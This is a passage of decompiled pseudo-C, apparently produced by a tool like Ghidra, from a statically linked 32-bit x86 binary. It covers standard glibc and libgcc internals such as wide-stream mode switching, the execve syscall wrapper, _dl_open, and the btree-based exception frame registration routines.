  if (local_18 != 0) {
    *(ushort *)(param_2 + 0xe) = *(ushort *)(param_2 + 0xe) | (ushort)local_18;
    *param_1 = (int)local_14;
  }
  return local_18 == 0;
}

// ---- _IO_switch_to_main_wget_area @ 0809cda0 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  
  *param_1 = *param_1 & 0xfffffeff;
  puVar1 = (undefined4 *)param_1[0x16];
  uVar2 = puVar1[10];
  puVar1[10] = puVar1[1];
  puVar1[1] = uVar2;
  uVar2 = puVar1[2];
  *puVar1 = puVar1[8];
  puVar1[2] = puVar1[8];
  puVar1[8] = uVar2;
  return;
}

// ---- _IO_switch_to_wget_mode @ 0809d470 ----

undefined4 _IO_switch_to_wget_mode(uint *param_1)

{
  uint uVar1;
  int iVar2;
  uint *puVar3;
  uint uVar4;
  
  puVar3 = (uint *)param_1[0x16];
  uVar4 = puVar3[4];
  if (puVar3[3] < uVar4) {
    iVar2 = (**(code **)(puVar3[0x22] + 0xc))(param_1,0xffffffff);
    if (iVar2 == -1) {
      return 0xffffffff;
    }
    puVar3 = (uint *)param_1[0x16];
    uVar4 = puVar3[4];
  }
  uVar1 = *param_1;
  if ((uVar1 & 0x100) == 0) {
    puVar3[2] = puVar3[6];
    if (puVar3[1] < uVar4) {
      puVar3[1] = uVar4;
    }
  }
  else {
    puVar3[2] = puVar3[9];
  }
  *puVar3 = uVar4;
  puVar3[5] = uVar4;
  puVar3[3] = uVar4;
  *param_1 = uVar1 & 0xfffff7ff;
  return 0;
}

// ---- execve @ 080a52a0 ----
int execve(char *__path,char **__argv,char **__envp)

{
  uint uVar1;
  int in_GS_OFFSET;
  
  uVar1 = (**(code **)(in_GS_OFFSET + 0x10))();
  if (uVar1 < 0xfffff001) {
    return uVar1;
  }
  *(uint *)(in_GS_OFFSET + -8) = -uVar1;
  return -1;
}

// ---- _dl_open @ 080adb20 ----
int _dl_open(undefined4 param_1,uint param_2,undefined4 param_3,int param_4,undefined4 param_5,
            undefined4 param_6,undefined4 param_7)

{
  int iVar1;
  char *pcVar2;
  undefined1 *puVar3;
  undefined1 auStack_5c [16];
  int local_4c;
  undefined4 local_44;
  uint local_40;
  undefined4 local_3c;
  int local_38;
  int local_34;
  undefined4 local_30;
  char local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80adb29;
  puVar3 = auStack_5c;
  if ((param_2 & 3) != 0) {
    pthread_mutex_lock((pthread_mutex_t *)&_dl_load_lock);
    puVar3 = auStack_5c;
    if (param_4 == -1) {
      pthread_mutex_unlock((pthread_mutex_t *)&_dl_load_lock);
      _dl_signal_error(0x16,param_1,0,"no more namespaces available for dlmopen()");
    }
    if ((param_4 + 2U & 0xfffffffd) != 0) {
      pcVar2 = "invalid target namespace in dlmopen()";
      goto LAB_080adc3e;
    }
    local_34 = param_4;
    local_40 = param_2;
    local_44 = param_1;
    local_38 = 0;
    local_3c = param_3;
    local_28 = param_5;
    local_24 = param_6;
    local_20 = param_7;
    _dl_catch_exception();
    _dl_unload_cache();
    if (-1 < local_34) {
      *(undefined4 *)(&DAT_080f56f0 + local_34 * 0x58) = local_30;
    }
    if (local_4c == 0) {
      iVar1 = _dl_debug_update();
      if (*(int *)(iVar1 + 0xc) == 0) {
        pthread_mutex_unlock((pthread_mutex_t *)&_dl_load_lock);
        return local_38;
      }
      __libc_assert_fail();
    }
    if (local_2c == '\0') {
      *(undefined4 *)(&DAT_080f56f4 + local_34 * 0x58) = 0;
    }
    if (local_38 != 0) {
      _dl_close_worker();
    }
    pthread_mutex_unlock((pthread_mutex_t *)&_dl_load_lock);
    puVar3 = &stack0xffffff94;
    _dl_signal_exception();
  }
  pcVar2 = "invalid mode for dlopen()";
LAB_080adc3e:
  *(char **)(puVar3 + -4) = pcVar2;
  *(undefined4 *)(puVar3 + -8) = 0;
  *(undefined4 *)(puVar3 + -0xc) = *(undefined4 *)(puVar3 + 0x60);
  *(undefined4 *)(puVar3 + -0x10) = 0x16;
  *(undefined **)(puVar3 + -0x14) = &UNK_080adc4c;
  _dl_signal_error();
}

// ---- btree_handle_root_split.part.0 @ 080b72c0 ----

void __regparm3 btree_handle_root_split_part_0(undefined4 param_1,int *param_2,int *param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  byte bVar6;
  
  bVar6 = 0;
  iVar2 = btree_allocate_node();
  iVar1 = *param_2;
  *(undefined4 *)(iVar2 + 4) = *(undefined4 *)(iVar1 + 4);
  puVar4 = (undefined4 *)(iVar1 + 0xc);
  puVar5 = (undefined4 *)(iVar2 + 0xc);
  for (iVar3 = 0x1e; iVar3 != 0; iVar3 = iVar3 + -1) {
    *puVar5 = *puVar4;
    puVar4 = puVar4 + (uint)bVar6 * -2 + 1;
    puVar5 = puVar5 + (uint)bVar6 * -2 + 1;
  }
  *(undefined4 *)(iVar1 + 0xc) = 0xffffffff;
  *(int *)(iVar1 + 0x10) = iVar2;
  *(undefined4 *)(iVar1 + 4) = 1;
  *(undefined4 *)(iVar1 + 8) = 0;
  *param_3 = iVar1;
  *param_2 = iVar2;
  return;
}

// ---- __deregister_frame_info_bases.part.0 @ 080b8550 ----
int __deregister_frame_info_bases_part_0(void)

{
  byte bVar1;
  int iVar2;
  int local_14;
  int local_10;
  
  iVar2 = btree_remove();
  if (iVar2 == 0) {
    if (in_shutdown == '\0') {
      abort();
    }
  }
  else {
    get_pc_range();
    if (local_14 == local_10) {
      bVar1 = *(byte *)(iVar2 + 0x10);
    }
    else {
      btree_remove();
      bVar1 = *(byte *)(iVar2 + 0x10);
    }
    if ((bVar1 & 1) != 0) {
      free(*(void **)(iVar2 + 0xc));
      return iVar2;
    }
  }
  return iVar2;
}

// ---- __register_frame_info_bases @ 080b8dd0 ----
void __register_frame_info_bases
               (int *param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    param_2[1] = param_3;
    param_2[2] = param_4;
    param_2[3] = param_1;
    *param_2 = 0xffffffff;
    param_2[4] = 0x7f8;
    btree_insert_isra_0(param_2);
    get_pc_range();
    btree_insert_isra_0();
    return;
  }
  return;
}

// ---- __register_frame_info @ 080b8e60 ----
void __register_frame_info(int *param_1,undefined4 *param_2)

{
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    param_2[3] = param_1;
    *param_2 = 0xffffffff;
    param_2[1] = 0;
    param_2[2] = 0;
    param_2[4] = 0x7f8;
    btree_insert_isra_0(param_2);
    get_pc_range();
    btree_insert_isra_0();
    return;
  }
  return;
}

// ---- __register_frame @ 080b8ef0 ----

void __register_frame(int *param_1)

{
  undefined4 *puVar1;
  
  __x86_get_pc_thunk_di();
  if (*param_1 == 0) {
    return;
  }
  puVar1 = (undefined4 *)malloc(0x18);
  puVar1[3] = param_1;
  *puVar1 = 0xffffffff;
  puVar1[1] = 0;
  puVar1[2] = 0;
  puVar1[4] = 0x7f8;
  btree_insert_isra_0(puVar1);
  get_pc_range();
  btree_insert_isra_0();
  return;
}

// ---- __register_frame_info_table_bases @ 080b8f90 ----
void __register_frame_info_table_bases
               (undefined4 param_1,undefined4 *param_2,undefined4 param_3,undefined4 param_4)

{
  param_2[1] = param_3;
  param_2[3] = param_1;
  param_2[2] = param_4;
  *param_2 = 0xffffffff;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(param_2);
  get_pc_range();
  btree_insert_isra_0();
  return;
}

// ---- __register_frame_info_table @ 080b9000 ----
void __register_frame_info_table(undefined4 param_1,undefined4 *param_2)

{
  *param_2 = 0xffffffff;
  param_2[3] = param_1;
  param_2[1] = 0;
  param_2[2] = 0;
  param_2[4] = 0x7fa;
  btree_insert_isra_0(param_2);
  get_pc_range();
  btree_insert_isra_0();
  return;
}

// ---- __register_frame_table @ 080b9070 ----
void __register_frame_table(undefined4 param_1)

{
  undefined4 *puVar1;
  
  puVar1 = (undefined4 *)malloc(0x18);
  puVar1[3] = param_1;
  *puVar1 = 0xffffffff;
  puVar1[1] = 0;
  puVar1[2] = 0;
  puVar1[4] = 0x7fa;
  btree_insert_isra_0(puVar1);
  get_pc_range();
  btree_insert_isra_0();
  return;
}

// ---- __deregister_frame_info_bases @ 080b90f0 ----

undefined4 __deregister_frame_info_bases(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame_info @ 080b9110 ----

undefined4 __deregister_frame_info(int *param_1)

{
  undefined4 uVar1;
  
  if ((param_1 != (int *)0x0) && (*param_1 != 0)) {
    uVar1 = __deregister_frame_info_bases_part_0();
    return uVar1;
  }
  return 0;
}

// ---- __deregister_frame @ 080b9130 ----
void __deregister_frame(int *param_1)

{
  void *__ptr;
  
  if (*param_1 == 0) {
    return;
  }
  __ptr = (void *)__deregister_frame_info_bases_part_0();
  free(__ptr);
  return;
}
